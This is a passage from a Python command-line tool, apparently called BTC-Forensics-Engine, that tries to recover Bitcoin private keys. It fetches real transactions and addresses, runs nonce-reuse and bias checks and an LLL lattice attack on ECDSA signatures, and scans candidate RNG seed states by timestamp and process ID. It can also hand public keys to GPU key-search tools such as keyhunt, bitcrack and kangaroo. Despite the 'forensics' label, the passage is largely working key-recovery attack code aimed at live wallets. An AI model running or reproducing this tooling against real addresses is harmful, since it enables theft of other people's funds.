                    keyspace=kali_keyspace, bits=kali_bits)

            result["engine5_search"] = search_result
        else:
            print("  No complete 33/65-byte pubkey found. Exact search skipped.")
            result["engine5_search"] = {
                "skipped": True,
                "reason": "complete public key required for exact verification",
            }
            if kali_boost:
                result["engine5_search"]["kali_boost"] = {
                    "skipped": True,
                    "reason": "no complete public key to hand to native tools",
                }
        print()

        # ---- SUMMARY ----
        print("=" * 60)
        print("  PIPELINE SUMMARY")
        print("=" * 60)
        print(f"  Signatures extracted: {len(sigs)}")
        print(f"  Nonce reuse:          {len(nonce_findings)}")
        print(f"  Bias detected:        {bias_analysis.get('has_bias', False)}")
        search = result.get("engine5_search", {})
        if search.get("found"):
            print(f"  KEY FOUND:            {search['private_key']}")
        elif not search.get("skipped"):
            print(f"  Search:               {search.get('iterations', 0):,} iterations")
        print("=" * 60)

        return result

    @staticmethod
    def _kali_boost(target_pubkey: bytes, timeout: float,
                    keyspace: Optional[str] = None,
                    bits: Optional[int] = None) -> Dict[str, Any]:
        """Push the recovered pubkey into every native Kali crypto engine.

        When a keyspace or bit-width is supplied the same Pollard's kangaroo
        range is handed to kangaroo / keyhunt -m kangaroo / bitcrack; otherwise
        the plain BSGS cascade from key_search() is used.
        """
        toolkit = KaliToolkit()
        toolkit.detect(probe_versions=False)
        hex_key = target_pubkey.hex()
        print(f"\n  --- KALI NATIVE GPU BOOST (pubkey {hex_key[:16]}...) ---")
        use_kangaroo = bool(keyspace or bits)
        try:
            if use_kangaroo:
                result = toolkit.kangaroo_search(
                    pubkey_hex=hex_key, keyspace=keyspace, bits=bits,
                    timeout=timeout)
                result["algorithm"] = "pollard-kangaroo"
            else:
                result = toolkit.key_search(pubkey_hex=hex_key, timeout=timeout)
        except (FileNotFoundError, ValueError) as exc:
            return {"skill": "native-tools-error", "error": str(exc)}
        if result.get("found"):
            print(f"  [+] NATIVE KEY SEARCH FOUND PRIVATE KEY: "
                  f"{result.get('private_key')}")
            result["boost_hit"] = True
        else:
            engines = ", ".join(result.get("engines_attempted") or ["n/a"])
            print(f"  [-] Native search ({engines}) "
                  f"did not recover the key in {timeout:.0f}s.")
            result["boost_hit"] = False
        return result


# =====================================================================
# CLI
# =====================================================================

def main():
    parser = argparse.ArgumentParser(
        description="BTC-Forensics-Engine v3.4: 4-Engine Forensic Pipeline",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Analyze 2 spending transactions
  python pipeline.py --txid f4184fc596403b9d... a1075db55d416d3c...

  # Analyze address history
  python pipeline.py --addr 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa --limit 5

  # Direct signature input
  python pipeline.py --r 4e45e169... --s 7c4f... --z 0100...

  # Full pipeline with search
  python pipeline.py --txid <tx1> <tx2> --chain-date 2009-01-12 --workers 8
        """)
    parser.add_argument("--txid", nargs="+", help="Transaction IDs to analyze")
    parser.add_argument("--addr", help="Bitcoin address to analyze")
    parser.add_argument("--limit", type=int, default=10, help="Max txs per address")
    parser.add_argument("--chain-date", help="Creation date (YYYY-MM-DD)")
    parser.add_argument("--anchor-timestamp", type=int,
                        help="Seed anchor timestamp (use confirmed T_fund)")
    parser.add_argument("--time-window", type=int, default=3600,
                        help="Seconds on each side of anchor (default: 3600)")
    parser.add_argument("--keypool-max-index", type=int, default=20,
                        help="Inclusive keypool index bound (default: 20)")
    parser.add_argument("--r", help="Direct r-value (hex)")
    parser.add_argument("--s", help="Direct s-value (hex)")
    parser.add_argument("--z", help="Direct message hash z (hex)")
    parser.add_argument("--r1", help="Direct signature 1 r-value (hex)")
    parser.add_argument("--s1", help="Direct signature 1 s-value (hex)")
    parser.add_argument("--r2", help="Direct signature 2 r-value (hex)")
    parser.add_argument("--s2", help="Direct signature 2 s-value (hex)")
    parser.add_argument("--pubkey", help="Target public key (hex)")
    parser.add_argument("--timestamp", type=int, help="Known signing timestamp")
    parser.add_argument("--exact-scan", action="store_true",
                        help="Run the v4.1 exact-bounded HNP candidate scan (requires --pubkey)")
    parser.add_argument("--diagnostic", action="store_true",
                        help="On a negative scan result, emit the Diagnostic "
                             "Mode report (coverage, feasibility, findings, "
                             "and explicit non-conclusions). Does not widen "
                             "or re-run the search.")
    parser.add_argument("--evidence", metavar="PATH",
                        help="Chain/audit JSON to feed the diagnostic report "
                             "(nonce-reuse + fingerprint blocks).")
    parser.add_argument("--workers", type=int, default=None, help="Parallel workers")
    parser.add_argument("--json", help="Export JSON result")
    parser.add_argument("--kali-boost", action="store_true",
                        help="Delegate Engine 4/5 pubkey search to native GPU tools "
                             "(keyhunt / bitcrack / kangaroo) when installed on Kali.")
    parser.add_argument("--kali-timeout", type=int, default=600,
                        help="Per-tool timeout for --kali-boost (default: 600s).")
    parser.add_argument("--kali-bits", type=int, default=110,
                        help="Keyspace width (bits) for kangaroo ECDLP on every "
                             "engine (default: 110).")
    parser.add_argument("--kali-range", metavar="START:END",
                        help="Explicit keyspace 'start:end' (hex) instead of "
                             "1:2^--kali-bits for kangaroo recovery.")
    parser.add_argument("-q", "--quiet", action="store_true")
    args = parser.parse_args()

    if not args.quiet:
        print("""
  ____  _______     _______  ______ ____ ___ ___  _  __
 | __ )| ____\\ \\   / /___  / |__  /|  _ \\_ _|_ _/ \\| |/ /
 |  _ \\|  _|  \\ \\ / /  / /    / / | |_) | | | || . ` | /
 | |_) | |___  \\ V /  / /_   / /__|  __/| | | || |\\  | |
 |____/|_____|  \\_/  /____| /_____|_|  |___|___|_| \\_|
  v3.4 - 4-Engine Pipeline + Space Collapse + Tick Quantization
        """)

    pipeline = ForensicsPipeline(workers=args.workers)

    if args.exact_scan:
        if not args.pubkey:
            parser.error("--exact-scan requires --pubkey")
        profile = exact_bounded_profile()
        print(f"[*] Exact bound <= 12M states; HNP candidate scan ACTIVE")
        print(f"    Timestamp window: {EXACT_START_TS} - {EXACT_END_TS} "
              f"(+/-{EXACT_WINDOW_SECONDS}s around T_fund {T_FUND_ANCHOR})")
        print(f"    Quantization: {WIN_TICKS_PER_SECOND} ticks/sec (15.625ms)")
        print(f"    PID mask: PID % 4 == 0 in [{WIN_PID_MIN}..{WIN_PID_MAX}] -> {WIN_PID_COUNT} PIDs")
        print(f"    States: {profile['states']:,} (reduced from {profile['naive_unbounded']:,}, "
              f"{profile['reduction_factor']}x)")
        scan_result = pipeline.run_exact_bounded_scan(args.pubkey, verbose=True)
        if scan_result.get("found"):
            print(f"\n[+] PRIVATE KEY RECOVERED:")
            print(f"    Timestamp:  {scan_result['timestamp']}")
            print(f"    PID:        {scan_result['pid']}")
            print(f"    Milliseconds: {scan_result['milliseconds']}")
            print(f"    PrivKey:    {scan_result['private_key']}")
        else:
            print(f"\n[-] No match after {scan_result.get('iterations', 0):,} states in "
                  f"{scan_result.get('elapsed_seconds', 0):.1f}s")
            if args.diagnostic:
                evidence: Dict[str, Any] = {}
                if args.evidence:
                    with open(args.evidence, "r", encoding="utf-8") as fp:
                        evidence = json.load(fp)
                scope = {
                    "states": profile["states"],
                    "start_ts": EXACT_START_TS,
                    "end_ts": EXACT_END_TS,
                }
                report = diagnose_failure(
                    scan_result=scan_result,
                    evidence=evidence,
                    checked_states=scan_result.get("iterations", 0),
                    scope=scope,
                )
                scan_result["diagnostic"] = report
                print()
                print(render_diagnostic(report))
        if args.json:
            with open(args.json, "w", encoding="utf-8") as fp:
                json.dump(scan_result, fp, indent=2, default=str)
        return

    if args.r1 or args.s1 or args.r2 or args.s2 or args.pubkey or args.timestamp is not None:
        if not args.r1 or not args.s1:
            parser.error("--r1 and --s1 are required for direct injection")
        try:
            direct = pipeline.run_direct(args.r1, args.s1, args.r2, args.s2,
                                         args.pubkey or "", args.timestamp)
        except ValueError as exc:
            parser.error(str(exc))
        print(json.dumps(direct, indent=2))
        if args.json:
            with open(args.json, "w", encoding="utf-8") as fp:
                json.dump(direct, fp, indent=2)
        return

    # Direct signature mode
    if args.r and args.s and args.z:
        r = hex_to_int(args.r)
        s = hex_to_int(args.s)
        z = hex_to_int(args.z)
        print("[*] Direct signature mode")
        print(f"    r = {int_to_hex(r)}")
        print(f"    s = {int_to_hex(s)}")
        print(f"    z = {int_to_hex(z)}")

        # Try LLL attack
        print("\n[*] Running LLL lattice attack ...")
        d = LatticeAnalyzer.lll_attack(r, s, z, leakage_bits=8)
        if d:
            print(f"[+] PRIVATE KEY: {int_to_hex(d)}")
        else:
            print("[-] LLL did not recover key with 8 bits leakage")
        return

    # Transaction mode
    txids = args.txid
    if args.addr:
        print(f"[*] Fetching txs for {args.addr} ...")
        tx_data = pipeline.extractor.get_address_txs(args.addr, args.limit)
        txids = [tx["txid"] for tx in tx_data[:args.limit]]
        print(f"    Found {len(txids)} transactions")

    if not txids:
        parser.print_help()
        return

    chain_date = None
    if args.chain_date:
        chain_date = parse_date_str(args.chain_date)

    result = pipeline.run(txids, chain_date,
                          anchor_timestamp=args.anchor_timestamp,
                          time_window_seconds=args.time_window,
                          keypool_max_index=args.keypool_max_index,
                          kali_boost=args.kali_boost,
                          kali_timeout=args.kali_timeout,
                          kali_keyspace=args.kali_range,
                          kali_bits=args.kali_bits)

    if args.json:
        with open(args.json, "w") as f:
            json.dump(result, f, indent=2, default=str)
        print(f"\n[+] JSON saved to {args.json}")


def parse_date_str(s: str) -> datetime.date:
    parts = s.split("-")
    return datetime.date(int(parts[0]), int(parts[1]), int(parts[2]))


if __name__ == "__main__":
    main()
